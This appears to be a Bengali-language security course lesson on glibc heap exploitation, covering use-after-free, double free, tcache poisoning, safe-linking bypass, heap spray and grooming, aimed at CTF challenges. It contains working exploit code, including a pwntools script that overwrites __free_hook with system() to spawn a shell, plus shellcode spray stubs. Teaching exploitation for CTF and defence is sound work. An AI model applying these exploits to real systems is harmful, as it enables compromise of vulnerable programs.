# ক্লাস ০৩: Heap Exploitation — Use-After-Free, Double Free ও Tcache 🧠

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** C memory management, GDB, ROP (Class 02)

---

## 🎯 এই ক্লাসে যা শিখবেন

- Heap memory structure (glibc malloc)
- Heap chunks, bins ও freelists
- Use-After-Free (UAF) exploitation
- Double Free vulnerability
- Tcache poisoning (modern glibc)
- Heap Spray technique

---

## ১. glibc Heap আর্কিটেকচার

```
malloc() call এর পর heap chunk কেমন দেখায়:

Allocated Chunk:
┌─────────────────────────┐
│  prev_size (8 bytes)    │  (যদি আগের chunk free থাকে)
├─────────────────────────┤
│  size (8 bytes)         │  chunk size + flags (P, M, A)
├─────────────────────────┤ ← user pointer এখানে শুরু
│  user data              │
│  ...                    │
└─────────────────────────┘

Free Chunk:
┌─────────────────────────┐
│  prev_size              │
├─────────────────────────┤
│  size | flags           │
├─────────────────────────┤
│  fd (forward pointer)   │  → পরের free chunk
├─────────────────────────┤
│  bk (backward pointer)  │  ← আগের free chunk
└─────────────────────────┘
```

### Bins (Free Lists)

```
Tcache     : 64 bins, size 0x10-0x400, per-thread, LIFO stack
Fast bins  : 10 bins, size 0x10-0xa0, singly linked, LIFO
Unsorted   : 1 bin, সব size, doubly linked
Small bins : 62 bins, size 0x10-0x3f0
Large bins : 63 bins, size > 0x400
```

---

## ২. Use-After-Free (UAF) Exploitation

```c
// uaf_vuln.c — ক্লাসিক UAF
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

typedef struct {
    char name[32];
    void (*print)(char*);   // function pointer!
} User;

void admin_shell() {
    printf("[!] Root shell!\n");
    system("/bin/bash");
}

void normal_print(char *name) {
    printf("Hello, %s!\n", name);
}

int main() {
    User *user = malloc(sizeof(User));
    user->print = normal_print;
    strcpy(user->name, "Alice");

    free(user);  // ← chunk tcache এ যায়

    // ❌ এখন freed memory তে নতুন alloc করা হয়
    char *attacker = malloc(sizeof(User));
    // admin_shell() address টা function pointer এর offset এ লিখুন
    *(long*)(attacker + 32) = (long)admin_shell;

    user->print(user->name);  // ← admin_shell() execute হবে!
    return 0;
}
```

### GDB দিয়ে UAF বিশ্লেষণ

```bash
gdb -q ./uaf_vuln

(gdb) break main
(gdb) run

# malloc এর পর heap দেখুন:
(gdb) heap chunks    # PEDA/pwndbg command
(gdb) x/20gx 0x555555559260   # chunk address

# free এর পর:
(gdb) heap bins     # tcache এ chunk দেখুন

# Exploit লেখার আগে offset বুঝুন:
(gdb) print &user->print
(gdb) print &user->name
```

---

## ৩. Tcache Poisoning (glibc >= 2.26)

```c
// tcache_poisoning.c
#include <stdio.h>
#include <stdlib.h>

int main() {
    // tcache এ 2টি chunk free করুন
    long *a = malloc(0x30);
    long *b = malloc(0x30);

    free(a);
    free(b);

    // tcache list: b → a → NULL
    // b এর fd pointer overwrite করুন target address তে
    *b = (long)0xdeadbeef;   // ❌ fd overwrite (target addr)

    // পরের 2টি malloc:
    malloc(0x30);             // b পাওয়া যাবে
    long *evil = malloc(0x30); // 0xdeadbeef তে allocation!

    printf("Got allocation at: %p\n", evil);
    // এখন evil → target address এ write করুন!
}
```

### Tcache Poisoning দিয়ে \_\_free_hook Overwrite

```python
#!/usr/bin/env python3
# tcache_exploit.py
from pwn import *

# লক্ষ্য: __free_hook কে system() দিয়ে overwrite
# তারপর free("/bin/sh") → system("/bin/sh")

p = process("./heap_challenge")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

# ─── Step 1: Heap leak ────────────────────────────────
p.sendlineafter(b"> ", b"1")  # Allocate chunk
p.sendlineafter(b"> ", b"1")  # Allocate another
p.sendlineafter(b"> ", b"2")  # Free chunk (gives UAF)

# ─── Step 2: libc leak (unsorted bin fd pointer) ─────
# 0x500+ size chunk কে unsorted bin এ পাঠান
# fd → libc এর main_arena area leak করে
p.sendlineafter(b"> ", b"3")  # Show/Print freed chunk
libc_leak = u64(p.recvline().strip().ljust(8, b"\x00"))
libc.address = libc_leak - 0x3ec760  # main_arena offset
log.info(f"libc base: {hex(libc.address)}")

FREE_HOOK = libc.symbols["__free_hook"]
SYSTEM    = libc.symbols["system"]
log.info(f"__free_hook: {hex(FREE_HOOK)}")

# ─── Step 3: Tcache poisoning ─────────────────────────
# Double free দিয়ে tcache list এ ঢুকুন, fd = __free_hook
p.sendlineafter(b"> ", b"6")  # Double free
p.sendlineafter(b"Data: ", p64(FREE_HOOK))  # fd overwrite

# ─── Step 4: Allocate ও __free_hook = system() ────────
p.sendlineafter(b"> ", b"1")  # Allocate (chunk A থেকে)
p.sendlineafter(b"> ", b"1")  # Allocate (__free_hook এ!)
p.sendlineafter(b"Data: ", p64(SYSTEM))   # write system() here

# ─── Step 5: Trigger ──────────────────────────────────
# free("/bin/sh") → system("/bin/sh")
p.sendlineafter(b"> ", b"1")  # alloc with "/bin/sh"
p.sendlineafter(b"Data: ", b"/bin/sh\x00")
p.sendlineafter(b"> ", b"2")  # free it → SHELL!
p.interactive()
```

---

## ৪. Double Free Vulnerability

```c
// double_free.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main() {
    char *buf1 = malloc(0x40);
    char *buf2 = malloc(0x40);

    free(buf1);
    free(buf1);   // ❌ Double free! (glibc < 2.29 এ bypass সম্ভব)
    // glibc 2.29+ এ tcache এ double free detection আছে:
    // তাই: free(buf1); free(buf2); free(buf1); — এই sequence কাজ করে

    // Tcache list এ এখন: buf1 → buf1 (cycle!)
    char *a = malloc(0x40);   // = buf1
    *(long*)a = (long)0xdeadbeef;  // fd = target address
    char *b = malloc(0x40);   // = buf1 (same chunk!)
    char *c = malloc(0x40);   // = target address এ allocation!

    printf("c = %p\n", c);
}
```

### Bypass করুন tcache double-free check (glibc 2.29+)

```python
# glibc 2.32+ এ tcache pointer mangling আছে:
# fd = ((&chunk->fd) >> 12) XOR next_ptr
# এই "safe linking" bypass করতে heap leak দরকার

# Bypass (যদি heap address leak হয়):
CHUNK_ADDR = heap_leak_addr
TCACHE_KEY = CHUNK_ADDR >> 12

SAFE_FD = TCACHE_KEY ^ FREE_HOOK  # mangled pointer
```

---

## ৫. Heap Spray — ASLR এর বিরুদ্ধে

```python
#!/usr/bin/env python3
# heap spray — ASLR বাইপাস করার আদিম পদ্ধতি
# বড় একটি area শেলকোড দিয়ে ভরে দিই, তারপর যেকোনো address jump করলেই হয়

from pwn import *

SHELLCODE = asm(shellcraft.sh())  # NOP sled + shellcode

NOP_SLED = b"\x90" * 512
BLOCK    = NOP_SLED + SHELLCODE + b"\x00" * (0x1000 - len(NOP_SLED) - len(SHELLCODE))

# Heap এ 256MB বরাদ্দ করুন NOP সহ
NUM_BLOCKS = 256
HEAP_START = 0x555555559000   # approximate heap start

for i in range(NUM_BLOCKS):
    # malloc call করুন program এ
    spray_payload = BLOCK * NUM_BLOCKS
    # EIP/RIP = heap এর মাঝামাঝি কোনো address
    TARGET = HEAP_START + (NUM_BLOCKS * 0x1000 // 2)
```

---

## ৬. Heap Grooming (Shaping)

```
Heap Grooming = Heap এর অবস্থা নিয়ন্ত্রণ করা
যাতে vulnerable allocation ঠিক আমাদের পাশে হয়।

টেকনিক:
1. Fill holes: ছোট chunk কে occupied করুন যাতে
   target chunk আমাদের controlled data এর পাশে হয়
2. Create holes: Free করুন যাতে specific position এ
   vulnerable chunk allocate হয়
3. Feng Shui: পর্যায়ক্রমে alloc/free করে heap shape করুন
```

```python
# heap grooming example (pseudocode)
chunks = []
# 1. অনেক chunk allocate করুন — holes fill করতে
for i in range(16):
    chunks.append(malloc(0x100))

# 2. কিছু free করুন নির্দিষ্ট pattern এ
for i in range(0, 16, 2):
    free(chunks[i])

# 3. এখন vulnerable code চালান
# exploit malloc → ঠিক আমাদের freed slot এ পড়বে
```

---

## ৭. House of Techniques

```
"House of" = glibc malloc এর বিভিন্ন আক্রমণ পরিবার:

House of Spirit:
- Fake chunk তৈরি করুন stack/data এ
- free() তে দিয়ে tcache/fastbin এ ঢোকান
- পরের malloc এ সেই fake chunk পান

House of Force (glibc < 2.29):
- top chunk size overwrite করুন 0xffffffffffffffff দিয়ে
- huge malloc করুন → top chunk target address এ চলে যায়
- পরের malloc টি target এ!

House of Einherjar:
- off-by-one দিয়ে prev_in_use bit clear করুন
- prev_size manipulate করুন
- free → consolidation → overlap chunk
```

---

## ৮. Real CTF Example: Pwnable.kr → fd, bof

```bash
# pwnable.kr এ কিছু heap challenge:
# toddler's bottle: uaf, cmd1, cmd2
# grotesque: heap exploitation

# HackTheBox Heap challenges:
# - "Bon-nie-Appetit" → heap UAF
# - "Secured Transfer" → heap overflow

# Pwn.college Heap challenges:
# Module: Heap Exploitation
# Level 1-15: progressively harder
```

---

## ৯. GDB দিয়ে Heap Debug করুন

```bash
# pwndbg plugin (heap analysis এর সেরা)
git clone https://github.com/pwndbg/pwndbg && cd pwndbg && ./setup.sh

# pwndbg heap commands:
(gdb) heap              # heap chunks সব দেখুন
(gdb) bins              # free lists দেখুন
(gdb) tcache            # tcache entries দেখুন
(gdb) malloc_chunk 0x555555559260   # specific chunk তথ্য
(gdb) vis_heap_chunks   # visual representation

# libc debug সংস্করণ (source code সহ)
sudo apt install libc6-dbg
```

---

## ✅ চেকলিস্ট

- [ ] glibc heap structure ও bins বুঝি
- [ ] Use-After-Free vulnerability identify করতে পারি
- [ ] Tcache poisoning exploit লিখতে পারি
- [ ] Double free bypass (glibc 2.29+) বুঝি
- [ ] \_\_free_hook overwrite দিয়ে shell পেয়েছি
- [ ] Heap grooming ধারণা বুঝি
- [ ] House of Spirit/Force ভূমিকা বুঝি
- [ ] pwndbg দিয়ে heap visualize করতে পারি

---

[⬅️ Class 02: ROP Chains](class-02.md) | [🏠 হোম](README.md) | [➡️ Class 04: Browser Exploitation](class-04.md)
